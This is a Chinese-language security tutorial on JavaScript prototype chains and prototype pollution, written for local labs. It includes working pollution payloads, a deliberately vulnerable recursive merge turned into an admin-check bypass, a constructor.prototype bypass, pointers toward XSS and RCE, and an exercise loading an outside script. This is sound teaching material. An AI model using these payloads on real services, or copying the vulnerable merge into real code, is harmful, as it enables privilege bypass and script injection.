原型链与原型链污染
========================================

本节导学
----------------------------------------
学完这一节，你能画出 JavaScript 的属性查找路径，说清一次 ``__proto__`` 赋值为什么会影响所有对象，并在本地把一次 JSON 合并打成权限绕过。
前置知识：对象与函数字面量、``this`` 与作用域（见 ``javascript/scope``）、JSON 解析。
工作中它出现在：审计任何"把外部 JSON 递归合并进配置"的代码；判断原型链污染型 XSS 与服务端 RCE 的可行性边界。

原理
----------------------------------------
JavaScript 没有"类字段默认值"这一层，对象的属性可以自己持有，也可以从别的对象继承。类比：``prototype`` 是模具，对象是成品，改模具，所有成品立刻跟着变。
因果链：属性查找沿 ``__proto__`` 链向上 → 链上的原型对象被所有实例共享 → 给共享原型加一个键，等于给全体对象加了这个键 → 业务代码用"取值即判断"的写法读取它 → 判定被改写。
关键区别在"写谁"：``obj.__proto__.x = 1`` 改的是原型，``obj.x = 1`` 改的是实例自己。

显式原型与隐式原型
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
- 显式原型 ``prototype``：函数独有，指向一个对象，用来放共享的方法与属性。
- 隐式原型 ``[[Prototype]]``：任何对象都有，ES5 起用 ``Object.getPrototypeOf()`` 读取，旧实现普遍支持 ``__proto__`` 访问器。
- ``__proto__`` 指向当前对象的原型对象；``prototype`` 指向以该函数为构造函数造出来的对象的原型对象。
- ``Object.prototype`` 是链的终点，它的 ``__proto__`` 为 ``null``。

new 的三步
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
- 创建空对象 ``var p = {}``
- 把 ``p.__proto__`` 指向 ``Person.prototype``
- 以 ``p`` 为 ``this`` 执行 ``Person.call(p)``

第二步是原型链唯一的接线处，也是污染能否生效的前提。

分类与判断
----------------------------------------
按入口位置分，判据是"外部字符串有没有走到对象的键上"。
- JSON 体递归合并：``merge``、深版本 ``Object.assign``、``$.extend(true, ...)``
- 查询串解析：``qs`` 一类解析器产出的对象被展开合并
- 按路径赋值：``lodash.set``、``dot-prop`` 这种"a.b.c"写法
- 模板上下文：渲染引擎把请求数据摊进 options
按载荷形态分，判据是键长什么样。
- ``__proto__``：最直接，被过滤得最多
- ``constructor.prototype``：过滤了 ``__proto__`` 但没防函数下钻时有效
- 直接覆盖原型成员：影响面最大，也最容易把进程搞崩
按影响分，判据是污染键被谁读取。
- 前端：被 DOM sink 读取，形成 XSS
- 服务端：被鉴权字段读取形成越权，被选项字段读取形成 RCE 或拒绝服务

前置知识速查
----------------------------------------
- 读原型：``Object.getPrototypeOf(obj)`` 与 ``obj.__proto__`` 等价
- 判自有属性：``obj.hasOwnProperty(k)`` 为 false 而取值非 undefined，说明来自原型
- ``for...in`` 会遍历继承来的可枚举属性，这是合并类函数被打穿的直接原因
- ``JSON.parse`` 本身安全，``{"__proto__":{}}`` 会变成自有属性；危险发生在之后的合并
- 属性查找只看链不看"谁定义过"，所以污染的键对早已创建的对象同样立刻可见

环境准备
----------------------------------------
- 运行时：Node.js 18 以上，任选目录建实验文件 ``proto.js``
- 浏览器侧：Chrome DevTools Console，用来观察同页面其它对象是否被连带污染
- 靶场：PortSwigger 的 prototype pollution 系列实验，地址统一写 TARGET:PORT
- 清理习惯：每次演示后 ``delete Object.prototype.键名``，否则后续实验全部失真

第一步：确认原型接线
----------------------------------------
::

    // proto.js
    var Person = function(){};
    var p = new Person();
    console.log(1, p.__proto__ === Person.prototype);
    console.log(2, Object.getPrototypeOf(p) === Person.prototype);
    console.log(3, Object.getPrototypeOf(Object.prototype));

应看到：依次输出 ``1 true``、``2 true``、``3 null``。第三行说明链有终点，前两行说明 ``new`` 确实把两者接上了。

第二步：看清属性是继承来的
----------------------------------------
::

    Person.prototype.age = 27;
    console.log(p.age, p.hasOwnProperty("age"));

应看到：``27 false``。取值成功而自有属性为假，这就是"从原型继承"的可观测特征，也是判断污染是否生效的通用手法。

第三步：最小污染实验
----------------------------------------
::

    var victim = {};
    console.log("before:", victim.isAdmin);
    ({}).__proto__.isAdmin = true;
    console.log("after:", victim.isAdmin);
    console.log("own?", victim.hasOwnProperty("isAdmin"));

应看到：``before: undefined``、``after: true``、``own? false``。``victim`` 从头到尾没被赋值，任何已创建的对象、数组、函数都会立刻读到这个键。

第四步：把入口收紧到一次请求
----------------------------------------
真实入口是合并。递归合并函数用 ``for...in`` 遍历，键名完全由请求体决定。
::

    function merge(target, source) {
      for (const key in source) {
        if (typeof target[key] === "object" && typeof source[key] === "object") {
          merge(target[key], source[key]);
        } else {
          target[key] = source[key];
        }
      }
      return target;
    }
    function handler(body) {
      const cfg = merge({}, JSON.parse(body));
      return cfg.isAdmin === true ? "ADMIN PANEL" : "guest";
    }
    console.log("正常请求:", handler('{"name":"tom"}'));
    merge({}, JSON.parse('{"__proto__":{"isAdmin":true}}'));
    console.log("之后任意请求:", handler('{"name":"tom"}'));

应看到：先 ``正常请求: guest``，再 ``之后任意请求: ADMIN PANEL``，而第二条请求里没有 ``isAdmin``。
同时要分清：``JSON.parse('{"__proto__":{"isAdmin":true}}')`` 单独使用时是安全的，它把 ``__proto__`` 变成自有属性，``({}).isAdmin`` 仍是 ``undefined``。

第五步：过滤 ``__proto__`` 后的旁路
----------------------------------------
按路径赋值是最常见的旁路，它不复用 ``typeof`` 判断，直接沿点号下钻。
::

    function setByPath(obj, path, val) {
      const keys = path.split(".");
      let cur = obj;
      for (let i = 0; i < keys.length - 1; i++) cur = cur[keys[i]];
      cur[keys[keys.length - 1]] = val;
    }
    setByPath({}, "constructor.prototype.polluted3", 1);
    console.log({}.polluted3);

应看到：``1``。``cur`` 先走到 ``Object`` 构造函数，再走到 ``Object.prototype``，最后一个键就落在共享原型上。
注意 ``{"constructor":{"prototype":{"x":1}}}`` 这种请求体在"只对 object 递归"的合并函数里通常无效，因为 ``typeof Object`` 是 ``function``；能不能打进去取决于合并实现是否把函数也当对象，必须对着目标代码试，不能照抄结论。

第六步：从污染到实际危害
----------------------------------------
::

    // 前端：污染键被 DOM sink 读取
    // merge({}, JSON.parse(decodeURIComponent(location.hash.slice(1))));
    // 之后任何新建组件若读 options.src 并直接写进 innerHTML，就形成 XSS
    // 服务端：污染键被鉴权字段读取，对应第四步的 ADMIN PANEL

应看到：前端侧在 Elements 面板里出现你插入的节点；服务端侧就是权限判断被翻转。
更进一步的 RCE 依赖具体库版本，例如旧版模板引擎会读取 options 里的函数体拼装字段、子进程封装会读取 options 里的执行参数。这类链路必须现场确认版本并本地复现，本节只给判断方法：污染键要能走到"拼接成代码"或"作为参数传给子进程"的那一行。

验证与判读
----------------------------------------
- 成功标志：一个从未被赋值的新对象读出了你写入的键，且 ``hasOwnProperty`` 为 ``false``。
- 失败先查三件事：入口函数是否真的递归（多数"深合并"只做一层）、键名是否被白名单拦掉、进程里是否已有别处冻结了 ``Object.prototype``。
- 复现时用 ``{}`` 这种新对象当探针，别用业务对象，避免被业务自身的赋值干扰判读。

常见坑
----------------------------------------
- 只测 ``__proto__``：过滤规则一变就下"没有漏洞"的结论，路径赋值与 ``constructor`` 变体都没试。
- 浏览器里污染后不清理：同一标签页后续实验全部失真。
- 混淆污染与赋值：``obj.isAdmin = true`` 不是漏洞，``obj.__proto__.isAdmin = true`` 才是。
- 忽略 ``for...in`` 与 ``Object.keys`` 的差别：只有前者带继承属性，判断合并实现时要看清用的是哪个。
- 把服务端结论直接搬到客户端：浏览器有 Origin 边界，跨站污染通常打不到别人的页面。

练习
----------------------------------------
1. 用 ``Object.create(null)`` 造一个没有原型的对象，重复第三步，解释污染为什么不成立。
2. 改第四步的 ``merge``，只用 ``Object.keys`` 遍历，验证 ``__proto__`` 还能不能打进去。
3. 给 ``merge`` 加"键名含 ``proto`` 就跳过"的过滤，再找出两条仍能绕过的路径。
4. 在浏览器靶场里用污染把某个组件的默认 ``src`` 改成 ``//example.com/x.js``，用 DevTools 确认节点被插入。
5. 写检测脚本：启动时给 ``Object.prototype`` 装一个探针 getter，任何读取都打印堆栈，用来看污染键在哪里被消费。

小结
----------------------------------------
原型链决定了属性可以来自别处，递归合并把"键由外部决定"引进来，两者叠加就是污染。判据只有两条：外部字符串能否变成原型上的键，这个键会被哪段代码读取。

参考链接
----------------------------------------
- `MDN：Object.prototype.__proto__ <https://developer.mozilla.org/zh-CN/docs/Web/JavaScript/Reference/Global_Objects/Object/proto>`_
- `PortSwigger：Prototype pollution <https://portswigger.net/web-security/prototype-pollution>`_
- `Prototype pollution attack（NorthSec 2018 议题材料） <https://github.com/HoLyVieR/prototype-pollution-nsec18>`_
